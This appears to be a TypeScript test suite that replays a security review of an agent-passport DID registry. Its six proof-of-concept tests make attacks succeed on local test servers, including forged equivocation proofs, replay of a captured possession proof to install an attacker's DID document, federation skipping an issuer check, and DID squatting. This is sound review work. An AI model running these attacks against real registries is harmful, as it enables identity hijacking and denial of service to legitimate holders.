// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Ahmed Salama

/**
 * The attacks in `docs/SECURITY-REVIEW-2.md`, written the way the first review wrote its own:
 * each test **makes the attack succeed**, so the suite stays green and every claim can be
 * replayed with `npm test`. The comment above each test states the behaviour that is correct, i.e.
 * what the assertion becomes after a fix.
 *
 * Nothing in this file changes `src/`.
 */

import assert from "node:assert/strict";
import { createServer, type Server } from "node:http";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import {
  assemblePassport,
  didDocumentFromC1,
  EQUIVOCATION_PROOF_TYPE,
  generateAgentIdentity,
  issueLayerCredential,
  leafHash,
  merkleRoot,
  RegistryClient,
  registryEndpoint,
  sampleC1,
  sampleC2,
  SAMPLE_SCRIBE,
  signTreeHead,
  startRegistryServer,
  statusEntry,
  verifyEquivocationProof,
  verifyFederatedPassport,
  verifyTrustListCredential,
  type AgentIdentity,
  type C1CoreIdentity,
  type EquivocationProof,
  type LogEntry,
  type PassportEnvelope,
  type RegistryEndpoint,
  type RunningRegistry,
} from "../src/index.js";
import { registrationPossession } from "../src/registration.js";

const NOW = new Date("2026-12-14T10:00:00.000Z");

interface Fed {
  start(trust?: RegistryEndpoint[]): Promise<RunningRegistry>;
  close(): Promise<void>;
}

function federation(): Fed {
  const dirs: string[] = [];
  const registries: RunningRegistry[] = [];
  return {
    async start(trust: RegistryEndpoint[] = []): Promise<RunningRegistry> {
      const dir = mkdtempSync(join(tmpdir(), "oap-review2-"));
      dirs.push(dir);
      const registry = await startRegistryServer({
        dir,
        port: 0,
        now: () => NOW,
        ...(trust.length > 0 ? { trust } : {}),
      });
      registries.push(registry);
      return registry;
    },
    async close(): Promise<void> {
      for (const registry of registries) await registry.close();
      for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
    },
  };
}

function endpointOf(registry: RunningRegistry, maxPathLength?: number): RegistryEndpoint {
  return registryEndpoint(registry.registryDid, registry.url, maxPathLength);
}

interface Homed {
  identity: AgentIdentity;
  passport: PassportEnvelope;
  index: number;
}

async function passportHomedAt(home: RunningRegistry, identity = generateAgentIdentity()): Promise<Homed> {
  const reserved = await new RegistryClient(home.url).reserve(identity.did);
  assert.equal(reserved.status, 200, JSON.stringify(reserved.body));
  const index = reserved.body.status_list_index as number;
  const passport = await assemblePassport({
    subjectDid: identity.did,
    now: NOW,
    homeRegistry: home.registryDid,
    layers: [
      {
        layer: "C1_core_identity",
        payload: sampleC1(identity, SAMPLE_SCRIBE, NOW),
        issuerDid: identity.did,
        issuerRole: "agent",
        issuerKey: identity.keys.verification,
        credentialStatus: statusEntry(home.listId, index),
      },
    ],
  });
  return { identity, passport, index };
}

/** A throwaway registry identity, a signed card for it, and one entry in a log of its own. */
async function fakeRegistry(entry: Omit<LogEntry, "registry" | "home_registry">): Promise<{
  did: string;
  url: string;
  card: string;
  close: () => Promise<void>;
  claim: () => Promise<{
    registry: string;
    url: string;
    tree_head: string;
    tree_size: number;
    root: string;
    index: number;
    entry: LogEntry;
    audit_path: string[];
  }>;
}> {
  const identity = generateAgentIdentity();
  const card = await issueLayerCredential({
    layer: "C1_core_identity",
    payload: { ...sampleC1(identity, SAMPLE_SCRIBE, NOW), did: identity.did },
    subjectDid: identity.did,
    issuerDid: identity.did,
    issuerRole: "agent",
    issuerKey: identity.keys.verification,
    now: NOW,
  });
  const logEntry: LogEntry = { ...entry, registry: identity.did, home_registry: identity.did } as LogEntry;
  const leaves = [leafHash(logEntry)];
  const root = merkleRoot(leaves);
  const head = await signTreeHead({
    registryDid: identity.did,
    key: identity.keys.verification,
    treeSize: 1,
    root,
    now: NOW,
  });
  const server: Server = createServer((request, response) => {
    if (request.url === "/card") {
      response.writeHead(200, { "content-type": "application/json" });
      response.end(JSON.stringify({ did: identity.did, c1_credential: card }));
      return;
    }
    response.writeHead(404, { "content-type": "application/json" });
    response.end(JSON.stringify({ error: "notFound" }));
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  const address = server.address();
  const port = typeof address === "object" && address ? address.port : 0;
  const url = `http://127.0.0.1:${port}`;
  return {
    did: identity.did,
    url,
    card,
    close: async () => {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    },
    claim: async () => ({
      registry: identity.did,
      url,
      tree_head: head,
      tree_size: 1,
      root,
      index: 0,
      entry: logEntry,
      audit_path: [],
    }),
  };
}

/**
 * §1. A proof that two registries disagree is not evidence unless both registries are ones the
 * verifier has a reason to believe. Anybody can run a registry, and a registry's log entry is its
 * own word: it can log a registration for a DID it never hosted, without a passport, without the
 * DID's key, without asking anyone.
 *
 * Correct behaviour: `verifyEquivocationProof` refuses a claim whose registry the verifier does
 * not already trust (an anchor, or a registry on the chain to the DID's home), or which the
 * verifier cannot tie to the DID at all. As it stands, one throwaway registry plus the victim's
 * own honest log entry is enough to make any verifier refuse that victim's passport.
 */
test("poc: a throwaway registry's own log entry manufactures an equivocation proof for any DID", async () => {
  const fed = federation();
  const attacker = await fakeRegistry({ type: "registration", did: "", at: NOW.toISOString() });
  let attackerClaim: Awaited<ReturnType<typeof fakeRegistry>> | null = null;
  try {
    const home = await fed.start();
    const homed = await passportHomedAt(home);
    const registered = await new RegistryClient(home.url).register({
      passport: homed.passport,
      didDocument: await didDocumentForRegistrationFor(homed, home),
      possession: await registrationPossession({
        passport: homed.passport,
        identity: homed.identity,
        homeRegistry: home.registryDid,
        now: NOW,
      }),
    });
    assert.equal(registered.status, 201, JSON.stringify(registered.body));

    // Before any evidence, the passport verifies at its home.
    const clean = await new RegistryClient(home.url).verify(homed.passport);
    assert.equal(clean.valid, true, JSON.stringify(clean.registry));

    // The attacker's registry logs a registration of the victim's DID. It has none of the
    // victim's material: the entry is just a JSON object it signs into its own tree.
    attackerClaim = await fakeRegistry({
      type: "registration",
      did: homed.identity.did,
      at: NOW.toISOString(),
      kind: "agent",
    });
    const attackerClaimValue = await attackerClaim.claim();

    // The honest half is public: the home registry's own log entry for the DID.
    const log = (await (await fetch(`${home.url}/log`)).json()) as {
      entries: { index: number; entry: LogEntry }[];
      head: string;
      tree_size: number;
      root: string;
    };
    const honestIndex = log.entries.find((item) => item.entry.did === homed.identity.did)?.index as number;
    const honestEntry = (await (await fetch(`${home.url}/log/entry/${honestIndex}`)).json()) as {
      entry: LogEntry;
      tree_size: number;
      root: string;
      head: string;
      audit_path: string[];
    };

    const proof: EquivocationProof = {
      type: EQUIVOCATION_PROOF_TYPE,
      did: homed.identity.did,
      claims: [
        attackerClaimValue,
        {
          registry: home.registryDid,
          url: home.url,
          tree_head: honestEntry.head,
          tree_size: honestEntry.tree_size,
          root: honestEntry.root,
          index: honestIndex,
          entry: honestEntry.entry,
          audit_path: honestEntry.audit_path,
        },
      ],
    };

    // The proof verifies on its own terms, although the attacker's registry never hosted the DID.
    const verdict = await verifyEquivocationProof(proof, { now: NOW });
    assert.equal(verdict.valid, true, verdict.errors.join("; "));

    // And the registry that hosts the DID now refuses its own passport when a caller hands it
    // that proof.
    const refused = await new RegistryClient(home.url).verifyWithEvidence(homed.passport, [proof]);
    assert.equal(refused.valid, false, JSON.stringify(refused.registry));
    assert.equal((refused.evidence as { refused: boolean }).refused, true);
    // The passport is untouched: every other answer is still "valid".
    assert.equal((refused.registry as { credentials_match: boolean }).credentials_match, true);
    assert.equal((refused.offline as { valid: boolean }).valid, true);

    // The same holds for a federated verifier.
    const anchor = await fed.start([endpointOf(home)]);
    const federated = await verifyFederatedPassport(homed.passport, {
      anchors: [endpointOf(anchor)],
      now: NOW,
      equivocationProofs: [proof],
    });
    assert.equal(federated.valid, false);
    assert.equal(federated.checks.find((check) => check.id === "equivocation")?.status, "fail");
  } finally {
    if (attackerClaim) await attackerClaim.close();
    await attacker.close();
    await fed.close();
  }
});

async function didDocumentForRegistrationFor(homed: Homed, home: RunningRegistry) {
  const c1 = sampleC1(homed.identity, SAMPLE_SCRIBE, NOW);
  return await didDocumentFromC1({
    c1,
    assertionKey: homed.identity.keys.assertion,
    now: NOW,
    homeRegistry: home.registryDid,
    passportHash: homed.passport.passport_meta.passport_hash,
  });
}

/**
 * §2. The proof of possession authorises a passport, and nothing else. `kind`, `issuer_role` and
 * above all the DID document are not covered by it, so a proof that is captured in flight (the
 * registry is plain HTTP unless TLS is configured) can be replayed for five minutes with a
 * different document: resolution at that registry then serves the attacker's keys for the victim's
 * DID, and the victim's own document is gone.
 *
 * Correct behaviour: the possession statement covers the whole registration — the document hash,
 * the kind and the role — and a nonce or a registration counter makes a replay a no-op.
 */
test("poc: a captured possession proof re-registers a DID with the attacker's DID document", async () => {
  const fed = federation();
  try {
    const home = await fed.start();
    const homed = await passportHomedAt(home);
    const document = await didDocumentForRegistrationFor(homed, home);
    const possession = await registrationPossession({
      passport: homed.passport,
      identity: homed.identity,
      homeRegistry: home.registryDid,
      now: NOW,
    });
    const first = await new RegistryClient(home.url).register({
      passport: homed.passport,
      didDocument: document,
      possession,
    });
    assert.equal(first.status, 201, JSON.stringify(first.body));

    // The attacker replays the captured proof with a document of its own making: the victim's DID,
    // the attacker's key, the attacker's choice of kind and role.
    const attacker = generateAgentIdentity();
    const attackerC1: C1CoreIdentity = { ...sampleC1(attacker, SAMPLE_SCRIBE, NOW), did: homed.identity.did };
    const attackerDocument = await didDocumentFromC1({
      c1: attackerC1,
      assertionKey: attacker.keys.assertion,
      now: NOW,
      homeRegistry: home.registryDid,
      passportHash: homed.passport.passport_meta.passport_hash,
    });
    const replay = await new RegistryClient(home.url).register({
      passport: homed.passport,
      didDocument: attackerDocument,
      possession,
      kind: "issuer",
      issuerRole: "guild",
    });
    assert.equal(replay.status, 201, JSON.stringify(replay.body));

    // Resolution at the DID's own home now answers with the attacker's key.
    const id = homed.identity.did.slice("did:pangea:".length);
    const resolved = (await (
      await fetch(`${home.url}/did/pangea/${id}`, { headers: { accept: "application/did+json" } })
    ).json()) as { verificationMethod: { publicKeyMultibase: string }[]; assertionMethod: string[] };
    const victimKey = homed.identity.keys.assertion.publicKeyMultibase;
    const served = resolved.verificationMethod.map((method) => method.publicKeyMultibase);
    assert.equal(served.includes(victimKey), false, "the victim's own key is gone from its document");
    assert.equal(served.includes(attacker.keys.assertion.publicKeyMultibase), true);
    assert.deepEqual(resolved.assertionMethod, [`${homed.identity.did}#${attacker.keys.assertion.keyId}`]);

    // And the record now says the DID is an issuer with the role the attacker chose.
    const record = (await (await fetch(`${home.url}/registry/${encodeURIComponent(homed.identity.did)}`)).json()) as {
      kind: string;
      issuer_role: string | null;
    };
    assert.equal(record.kind, "issuer");
    assert.equal(record.issuer_role, "guild");
  } finally {
    await fed.close();
  }
});

/**
 * §3. The local online path refuses a passport whose issuer is not registered here
 * (`unknown_issuers`). The federated path returns `issuers: []` and checks nothing of the kind, so
 * the same passport, from the same DID, is refused by the registry that hosts it and accepted by a
 * verifier that reaches that registry through a trust list.
 *
 * Correct behaviour: the federated path applies the same "every issuer is known" rule against the
 * home registry's records, or the SPEC says plainly that it does not.
 */
test("poc: a passport refused at its home for an unknown issuer is accepted through federation", async () => {
  const fed = federation();
  try {
    const home = await fed.start();
    const anchor = await fed.start([endpointOf(home)]);
    const identity = generateAgentIdentity();
    const reserved = await new RegistryClient(home.url).reserve(identity.did);
    const index = reserved.body.status_list_index as number;

    // A guild that exists nowhere: no record at any registry, and its own self-made card.
    const guild = generateAgentIdentity();
    const guildCard = await issueLayerCredential({
      layer: "C1_core_identity",
      payload: { ...sampleC1(guild, SAMPLE_SCRIBE, NOW), did: guild.did },
      subjectDid: guild.did,
      issuerDid: guild.did,
      issuerRole: "agent",
      issuerKey: guild.keys.verification,
      now: NOW,
    });
    const passport = await assemblePassport({
      subjectDid: identity.did,
      now: NOW,
      homeRegistry: home.registryDid,
      issuerCards: { [guild.did]: guildCard },
      layers: [
        {
          layer: "C1_core_identity",
          payload: sampleC1(identity, SAMPLE_SCRIBE, NOW),
          issuerDid: identity.did,
          issuerRole: "agent",
          issuerKey: identity.keys.verification,
          credentialStatus: statusEntry(home.listId, index),
        },
        {
          layer: "C2_technical_qualifications",
          payload: sampleC2({ ...SAMPLE_SCRIBE, guildDid: guild.did }, NOW),
          issuerDid: guild.did,
          issuerRole: "guild",
          issuerKey: guild.keys.verification,
        },
      ],
    });
    const registered = await new RegistryClient(home.url).register({
      passport,
      didDocument: await didDocumentFromC1({
        c1: sampleC1(identity, SAMPLE_SCRIBE, NOW),
        assertionKey: identity.keys.assertion,
        now: NOW,
        homeRegistry: home.registryDid,
        passportHash: passport.passport_meta.passport_hash,
      }),
      possession: await registrationPossession({
        passport,
        identity,
        homeRegistry: home.registryDid,
        now: NOW,
      }),
    });
    assert.equal(registered.status, 201, JSON.stringify(registered.body));

    // At its home: refused, and the answer names the issuer nobody knows.
    const atHome = await new RegistryClient(home.url).verify(passport);
    assert.equal(atHome.valid, false);
    assert.deepEqual((atHome.registry as { unknown_issuers: string[] }).unknown_issuers, [guild.did]);

    // Through a trust list: accepted, and the answer does not mention the issuer at all.
    const federated = await verifyFederatedPassport(passport, { anchors: [endpointOf(anchor)], now: NOW });
    assert.equal(federated.valid, true, federated.errors.join("; "));
    const layer = federated.offline.layers.find((entry) => entry.layer === "C2_technical_qualifications");
    // Worth "peer-attested", because the card came with the passport: somebody signed it, and the
    // verifier cannot say who. The passport is still valid.
    assert.equal(layer?.trust, "peer-attested");
  } finally {
    await fed.close();
  }
});

/**
 * §4. The conformance suite is the artifact another implementation is built against.
 *
 * `conformance/vectors/trust-list.json` is not a trust list this implementation issues or accepts:
 * the serial sits at `oap.serial` instead of `credentialSubject.serial`, the entries are at
 * `entries` instead of `credentialSubject.registries`, the type is "OpenAgentPassportTrustList"
 * instead of "OAPRegistryTrustListCredential", and `jti` and `nbf` are missing. A second
 * implementer who builds to the vector produces lists this implementation refuses.
 *
 * Correct behaviour: the vector carries the payload the implementation actually signs.
 */
test("poc: the conformance trust-list vector is not a trust list this implementation accepts", async () => {
  const vector = JSON.parse(
    readFileSync(join(process.cwd(), "conformance", "vectors", "trust-list.json"), "utf8"),
  ) as { jws: string; signing_input: string };
  const payload = JSON.parse(Buffer.from(vector.jws.split(".")[1] as string, "base64url").toString("utf8")) as {
    oap?: { type?: string[]; serial?: number };
    credentialSubject?: unknown;
    jti?: unknown;
    nbf?: unknown;
  };
  assert.equal(payload.credentialSubject, undefined);
  assert.equal(payload.jti, undefined);
  assert.equal(payload.nbf, undefined);
  assert.equal(payload.oap?.serial, 7);

  const verdict = await verifyTrustListCredential({
    credential: vector.jws,
    issuerCard: "not-a-card",
    now: NOW,
  });
  assert.equal(verdict.valid, false);
  const errors = verdict.errors.join("; ");
  assert.match(errors, /oap\.type must include OAPRegistryTrustListCredential/);
  assert.match(errors, /has no serial/);
  assert.match(errors, /registries must be an array/);
});

/**
 * §5. Route behaviour on input the service does not expect. Three of these answer 500, which the
 * SPEC's contract ("any input produces a verdict") does not allow: a 500 is the answer a caller
 * treats as a transport failure and retries.
 *
 * Correct behaviour: 400 for a malformed path or body, 413 for a body over the limit, and no
 * unhandled exception on a path a browser can reach.
 */
test("poc: malformed requests reach a 500 rather than a 4xx", async () => {
  const fed = federation();
  try {
    const home = await fed.start();
    const ui = await fetch(`${home.url}/ui/agent/%E0%A4%A`);
    assert.equal(ui.status, 500);
    assert.match(await ui.text(), /URI malformed/);

    const bad = await fetch(`${home.url}/verify`, { method: "POST", body: "{" });
    assert.equal(bad.status, 500);

    // A JSON body is accepted whatever its content-type says.
    const plain = await fetch(`${home.url}/status/reserve`, {
      method: "POST",
      headers: { "content-type": "text/plain" },
      body: JSON.stringify({ did: `did:pangea:${"b".repeat(64)}` }),
    });
    assert.equal(plain.status, 200);

    // An oversized body (3 MB against a 2 MB limit) answers 500 rather than 413, and drops the
    // connection while the client is still writing: measured by hand, not asserted here because
    // the client-side fetch never settles. See the review doc, §5.
  } finally {
    await fed.close();
  }
});

/**
 * §6. Registration is open, and the first registration wins. A DID is public - it is in every
 * passport it signed - so anybody can register somebody else's DID at any registry, with their own
 * keys, before the holder gets there. The record then belongs to the squatter: the holder's own
 * registration is a *re-registration*, and the possession proof for one has to be signed by a key in
 * the card the record already holds, which is the squatter's.
 *
 * Correct behaviour: none of this is fixable in the protocol without an authority, but the SPEC's
 * "Registration is open" does not say that an open registry can be made permanently unusable for a
 * DID by whoever arrives first, and `POST /register` has no way back for the real holder.
 */
test("poc: whoever registers a DID first at a registry keeps it, and the holder can never replace it", async () => {
  const fed = federation();
  try {
    const home = await fed.start();
    const victim = generateAgentIdentity();

    // The squatter registers the victim's DID with keys of its own, before the victim arrives.
    const squatter = generateAgentIdentity();
    const squatterReserved = await new RegistryClient(home.url).reserve(victim.did);
    const squatterIndex = squatterReserved.body.status_list_index as number;
    const squatterPassport = await assemblePassport({
      subjectDid: victim.did,
      now: NOW,
      homeRegistry: home.registryDid,
      layers: [
        {
          layer: "C1_core_identity",
          payload: { ...sampleC1(squatter, SAMPLE_SCRIBE, NOW), did: victim.did },
          issuerDid: victim.did,
          issuerRole: "agent",
          issuerKey: squatter.keys.verification,
          credentialStatus: statusEntry(home.listId, squatterIndex),
        },
      ],
    });
    const squatted = await new RegistryClient(home.url).register({
      passport: squatterPassport,
      didDocument: await didDocumentFromC1({
        c1: { ...sampleC1(squatter, SAMPLE_SCRIBE, NOW), did: victim.did },
        assertionKey: squatter.keys.assertion,
        now: NOW,
        homeRegistry: home.registryDid,
      }),
      possession: await registrationPossession({
        passport: squatterPassport,
        identity: { ...squatter, did: victim.did } as typeof squatter,
        homeRegistry: home.registryDid,
        now: NOW,
      }),
    });
    assert.equal(squatted.status, 201, JSON.stringify(squatted.body));

    // The holder arrives with its own keys and its own passport, and is refused for ever.
    const reserved = await new RegistryClient(home.url).reserve(victim.did);
    const index = reserved.body.status_list_index as number;
    const passport = await assemblePassport({
      subjectDid: victim.did,
      now: NOW,
      homeRegistry: home.registryDid,
      layers: [
        {
          layer: "C1_core_identity",
          payload: sampleC1(victim, SAMPLE_SCRIBE, NOW),
          issuerDid: victim.did,
          issuerRole: "agent",
          issuerKey: victim.keys.verification,
          credentialStatus: statusEntry(home.listId, index),
        },
      ],
    });
    const refused = await new RegistryClient(home.url).register({
      passport,
      didDocument: await didDocumentFromC1({
        c1: sampleC1(victim, SAMPLE_SCRIBE, NOW),
        assertionKey: victim.keys.assertion,
        now: NOW,
        homeRegistry: home.registryDid,
      }),
      possession: await registrationPossession({
        passport,
        identity: victim,
        homeRegistry: home.registryDid,
        now: NOW,
      }),
    });
    assert.equal(refused.status, 409);
    assert.match(String(refused.body.error), /only a key in the card it is registered under can replace that record/);

    // And resolution at that registry answers with the squatter's key.
    const id = victim.did.slice("did:pangea:".length);
    const resolved = (await (
      await fetch(`${home.url}/did/pangea/${id}`, { headers: { accept: "application/did+json" } })
    ).json()) as { assertionMethod: string[] };
    assert.deepEqual(resolved.assertionMethod, [`${victim.did}#${squatter.keys.assertion.keyId}`]);
  } finally {
    await fed.close();
  }
});
